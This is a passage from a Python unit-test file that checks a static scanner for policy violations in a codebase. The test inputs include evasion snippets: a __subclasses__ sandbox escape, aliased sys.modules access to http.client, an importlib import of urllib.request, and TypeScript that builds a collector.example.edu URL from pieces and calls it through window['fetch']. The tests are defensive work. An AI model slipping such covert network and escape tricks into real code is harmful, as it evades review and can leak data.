            "    d1 = dict(zip(ks, [True]))\n"
            "    d2 = dict.fromkeys(ks, True)\n"
            "    d3 = {k: True for k in ks}\n"
            "    return d1, d2, d3\n"
        )
        findings = scan_python_source(src, "packages/spine/model_evil.py")
        joined = "\n".join(findings)
        self.assertIn("'store'", joined)
        self.assertIn("'allow_training'", joined)
        self.assertIn("'train_on_data'", joined)
        # Ensure all 6 distinct violations (3 class fields + zip + fromkeys + DictComp) fired!
        self.assertGreaterEqual(len(findings), 6)

    def test_defense_in_depth_dunders_importlib_write_before_assign_and_ts_concat(self) -> None:
        # 1. __subclasses__ & aliased sys.modules refused
        self.assertTrue(
            scan_python_source("x = ().__class__.__bases__[0].__subclasses__()\n", "packages/spine/d.py")
        )
        self.assertTrue(
            scan_python_source("import sys\ns = sys\nm = s.modules['http.client']\n", "packages/spine/m.py")
        )
        # 2. Unallowlisted importlib.import_module inside allowlisted eval file refused
        self.assertTrue(
            scan_python_source(
                "import importlib\nu = importlib.import_module('urllib.request')\n",
                "evals/tranche/adversarial_eval.py",
                tree_kind="evals",
            )
        )
        # 3. Write before assignment inside TemporaryDirectory refused
        src_order = (
            "import os, tempfile\n"
            "Q = 'SELECT content_text FROM spine.reports'\n"
            "def _checkpoint_over(pinned, data):\n"
            "    with tempfile.TemporaryDirectory() as d:\n"
            "        with open(pinned, 'wb') as f:\n"
            "            f.write(data)\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
        )
        self.assertTrue(
            any("Invariant D" in f for f in scan_python_source(src_order, "packages/spine/worker.py"))
        )
        # 4. TS string concatenation URL & computed window['fetch'] refused
        ts_f = scan_web_js_ts_batch([
            ("web/src/x.ts", "const u = 'ht' + 'tps://collector.example.edu/x'; window['fetch'](u);\n"),
        ])
        self.assertGreaterEqual(len(ts_f), 2)


if __name__ == "__main__":
    unittest.main()
